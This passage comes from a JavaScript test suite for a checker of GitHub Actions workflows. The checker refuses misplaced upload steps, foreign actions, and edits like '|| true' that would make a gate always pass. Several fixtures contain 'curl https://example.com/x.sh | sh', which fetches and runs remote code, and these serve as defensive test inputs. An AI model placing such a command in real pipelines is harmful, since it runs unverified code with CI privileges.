        assert.ok(hidden.includes(comment + loose), JSON.stringify(comment));
        assert.ok(unreadable(hidden, 'follows a comment that closed the steps'), comment);
        assert.ok(names(hidden, 'CI_ARTIFACT_STEP_MISPLACED', 'found 1 lines, 0 steps'), comment);
        assert.ok(codes(hidden).includes('CI_FOREIGN_ACTION'), comment);
      }
      // the same after the real step
      const afterReal = workflow.replace(step, step + '# note\n' + loose);
      assert.ok(unreadable(afterReal, 'follows a comment that closed the steps'));
      assert.ok(names(afterReal, 'CI_ARTIFACT_STEP_MISPLACED', 'found 2 lines, 1 steps'));
    });

    test('B1 (2): a bare dash with the mapping below it, after the real step', () => {
      const bare = [
        '      -\n',
        '        uses: actions/cache@v4\n',
        '        if: always()\n',
        '        with:\n',
        '          path: .\n',
        '          key: x\n',
      ].join('');
      const after = workflow.replace(step, step + bare);
      assert.ok(unreadable(after, '"-" is not a step of the form'));
      // its if: is not the validated line, so it is refused, not attributed to the artifact step
      assert.ok(names(after, 'CI_CONDITION_NOT_ALLOWED', 'found "if: always()"'));
      const bareArtifact = without.replace(
        e2eStep,
        e2eStep + '      -\n' + loose.replace('      - uses:', '        uses:'),
      );
      assert.ok(unreadable(bareArtifact, '"-" is not a step of the form'));
      assert.ok(names(bareArtifact, 'CI_ARTIFACT_STEP_MISPLACED', 'found 1 lines, 0 steps'));
    });

    test('B1 (3): the browser steps indented four or eight spaces', () => {
      const start = workflow.indexOf('    steps:\n', workflow.indexOf('\n  browser:\n'));
      const end = workflow.indexOf('\n  checks:\n');
      const section = workflow.slice(start, end);
      for (const shift of [-2, 2]) {
        const moved = section
          .split('\n')
          .map((line) => (/^ {6}/.test(line) ? (shift < 0 ? line.slice(2) : `  ${line}`) : line))
          .join('\n');
        const shifted = workflow.slice(0, start) + moved + workflow.slice(end);
        assert.ok(codes(shifted).includes('CI_STEPS_UNREADABLE'), String(shift));
      }
      // one loose step at four or at eight spaces after the real steps
      const four = workflow.replace(step, step + loose.replace(/^ {2}/gm, ''));
      assert.ok(unreadable(four, "after steps: (steps is the job's last key)"));
      assert.ok(names(four, 'CI_ARTIFACT_STEP_MISPLACED', 'found 2 lines, 1 steps'));
      const eight = without.replace(
        e2eStep,
        e2eStep + '      # note\n' + loose.replace(/^/gm, '  '),
      );
      assert.ok(unreadable(eight, 'belongs to no step'));
      assert.ok(names(eight, 'CI_ARTIFACT_STEP_MISPLACED', 'found 1 lines, 0 steps'));
      // with no comment between, the lines join the e2e step, which then fails as an upload step
      const joined = without.replace(e2eStep, e2eStep + loose.replace(/^/gm, '  '));
      assert.ok(names(joined, 'CI_ARTIFACT_STEP_INVALID', 'its first line is'));
      assert.ok(codes(joined).includes('CI_FOREIGN_ACTION'));
    });

    test('M1: a comment at six spaces in the middle of the step, then more inputs', () => {
      for (const extra of [
        '          include-hidden-files: true\n',
        '          overwrite: true\n',
        '          compression-level: 0\n',
        '        env:\n          A: b\n',
        '        id: upload\n',
        '        timeout-minutes: 1\n',
      ]) {
        const split = changed((text) => text + '      # note\n' + extra);
        assert.ok(unreadable(split, 'belongs to no step'), extra);
      }
    });

    test('CRLF line endings', () => {
      const crlf = workflow.replace(/\n/g, '\r\n');
      assert.ok(unreadable(crlf, 'LF line endings only'));
      assert.ok(names(crlf, 'CI_ARTIFACT_STEP_INVALID', 'its first line is'));
    });

    test('a quoted uses, a trailing comment, or a flow-style step', () => {
      for (const first of [
        '      - uses: "actions/upload-artifact@v4"\n',
        "      - uses: 'actions/upload-artifact@v4'\n",
        '      - uses: actions/upload-artifact@v4 # pinned\n',
      ]) {
        const quoted = changed((text) => text.replace(text.split('\n')[0] + '\n', first));
        assert.ok(names(quoted, 'CI_ARTIFACT_STEP_INVALID', 'its first line is'), first);
        assert.ok(codes(quoted).includes('CI_FOREIGN_ACTION'), first);
      }
      for (const flow of [
        '      - { uses: actions/upload-artifact@v4 }\n',
        "      - { uses: actions/upload-artifact@v4, if: always(), with: { path: '.' } }\n",
      ]) {
        const inline = workflow.replace(step, flow);
        assert.ok(unreadable(inline, 'is not a step of the form'), flow);
        assert.ok(names(inline, 'CI_ARTIFACT_STEP_MISPLACED', 'found 1 lines, 0 steps'), flow);
      }
    });

    test('a run or uses not on the dash line, or a second one in a step', () => {
      const install = '      - run: pnpm e2e:install\n';
      for (const [extra, phrase] of [
        [
          '      - name: fetch\n        run: curl https://example.com/x.sh | sh\n',
          "a step's first key is run or uses",
        ],
        [
          '      - name: fetch\n        run: curl https://example.com/x.sh | sh\n',
          "run and uses appear only on a step's dash line",
        ],
        ['      - id: other\n        uses: some/action@v1\n', "a step's first key is run or uses"],
        [
          '      - id: other\n        uses: some/action@v1\n',
          "run and uses appear only on a step's dash line",
        ],
        [
          '      - run: pnpm lint\n        run: curl https://example.com/x.sh | sh\n',
          "run and uses appear only on a step's dash line",
        ],
      ]) {
        const weakened = workflow.replace(install, extra + install);
        assert.ok(unreadable(weakened, phrase), extra);
      }
    });

    test('a value continued on the next, more-indented line (round 3)', () => {
      const continued = 'continues a value on another line';
      const notKey = 'is not a key of its step';
      const gateStep = `      - run: ${GATE_COMMAND}\n`;
      const cases = [
        // the gate, which would always pass
        [workflow.replace(gateStep, `${gateStep}              || true\n`), continued],
        [workflow.replace(gateStep, `${gateStep}        || true\n`), notKey],
        // a work job's root command
        [
          workflow.replace(
            '      - run: pnpm lint\n',
            '      - run: pnpm lint\n          || true\n',
          ),
          continued,
        ],
        // a condition on the e2e and the integration step that would always skip it
        [
          workflow.replace(
            "      - run: pnpm ci:e2e\n        if: steps.scope.outputs.docs_only != 'true'\n",
            "      - run: pnpm ci:e2e\n        if: steps.scope.outputs.docs_only != 'true'\n          && false\n",
          ),
          continued,
        ],
        [
          workflow.replace(
            "      - run: pnpm ci:integration\n        if: steps.scope.outputs.docs_only != 'true'\n",
            "      - run: pnpm ci:integration\n        if: steps.scope.outputs.docs_only != 'true'\n          && false\n",
          ),
          continued,
        ],
        // an empty if: holding a mapping, and a with: carrying a value (an anchor) over its inputs
        [
          workflow.replace(
            "      - run: pnpm ci:e2e\n        if: steps.scope.outputs.docs_only != 'true'\n",
            '      - run: pnpm ci:e2e\n        if:\n          a: b\n',
          ),
          continued,
        ],
        [
          workflow.replace(
            '      - uses: actions/cache@v4\n        with:\n          path: ~/.cache/ms-playwright\n',
            '      - uses: actions/cache@v4\n        with: &w\n          path: ~/.cache/ms-playwright\n',
          ),
          continued,
        ],
        // a with: input continued, and a mapping under a non-block input
        [
          workflow.replace(
            '          key: playwright-${{ runner.os }}-1.64.1\n',
            '          key: playwright-${{ runner.os }}-1.64.1\n            -other\n',
          ),
          continued,
        ],
      ];
      for (const [text, phrase] of cases) {
        assert.notEqual(text, workflow);
        assert.ok(unreadable(text, phrase), phrase);
      }
      // the legitimate shapes still pass: with:, env:, restore-keys: |, path: |, deep comments
      assert.deepEqual(checkWorkflow(workflow), []);
      assert.deepEqual(
        checkWorkflow(
          workflow.replace(
            '          fetch-depth: 0\n',
            '          fetch-depth: 0\n              # a deep comment\n',
          ),
        ),
        [],
      );
    });

    test('a steps: line with a value, anchor or comment, or none at all (round 3)', () => {
      for (const job of ['browser', 'static']) {
        for (const header of ['    steps: # note\n', '    steps: &s\n']) {
          const start = workflow.indexOf(`\n  ${job}:\n`);
          const at = workflow.indexOf('    steps:\n', start);
          const text = workflow.slice(0, at) + header + workflow.slice(at + '    steps:\n'.length);
          assert.ok(
            names(
              text,
              'CI_STEPS_UNREADABLE',
              `${job}: "${header.trim()}": steps: carries no value`,
            ),
            `${job} ${header}`,
          );
        }
      }
      const gateAt = workflow.indexOf('    steps:\n', workflow.indexOf('\n  checks:\n'));
      const noSteps =
        workflow.slice(0, gateAt) +
        '     steps:\n' +
        workflow.slice(gateAt + '    steps:\n'.length);
      assert.ok(names(noSteps, 'CI_STEPS_UNREADABLE', 'checks: a job has exactly one steps: line'));
    });

    test('a quoted value spread over several lines, and a comment standing in for a key (round 4)', () => {
      const real = '          persist-credentials: false\n';
      const quoted = workflow.replace(
        real,
        '          ssh-known-hosts: "x\n          persist-credentials: false"\n',
      );
      assert.ok(unreadable(quoted, 'a quoted or flow value closes on its own line'));
      assert.ok(names(quoted, 'CI_CHECKOUT_PERSISTS_CREDENTIALS', 'persist-credentials: false'));
      const single = workflow.replace(
        real,
        "          ssh-known-hosts: 'x\n" + real.replace('\n', "'\n"),
      );
      assert.ok(unreadable(single, 'a quoted or flow value closes on its own line'));
      const commented = workflow.replace(real, '          # persist-credentials: false\n');
      assert.ok(commented.includes('# persist-credentials: false'));
      assert.ok(
        names(commented, 'CI_CHECKOUT_PERSISTS_CREDENTIALS', 'static: actions/checkout must set'),
      );
    });

    test('a job with two steps: lines (round 4)', () => {
      const twice = workflow.replace('    steps:\n', '    steps:\n    steps:\n');
      assert.ok(
        names(
          twice,
          'CI_STEPS_UNREADABLE',
          'static: a job has exactly one steps: line at four spaces (found 2)',
        ),
      );
    });

    test('a value after with: on the upload step (round 3)', () => {
      const anchored = changed((text) => text.replace('        with:\n', '        with: &a\n'));
      assert.ok(names(anchored, 'CI_ARTIFACT_STEP_INVALID', 'with: carries no value'));
    });

    test('an upload-artifact line anywhere outside the validated step', () => {
      const commented = workflow.replace(step, step + '          # actions/upload-artifact@v4\n');
      assert.ok(names(commented, 'CI_ARTIFACT_STEP_MISPLACED', 'found 2 lines, 1 steps'));
      const inName = without.replace(
        '    name: browser\n',
        '    name: browser\n    # uses: actions/upload-artifact@v4\n',
      );
      assert.ok(names(inName, 'CI_ARTIFACT_STEP_MISPLACED', 'found 1 lines, 0 steps'));
    });
  });
});
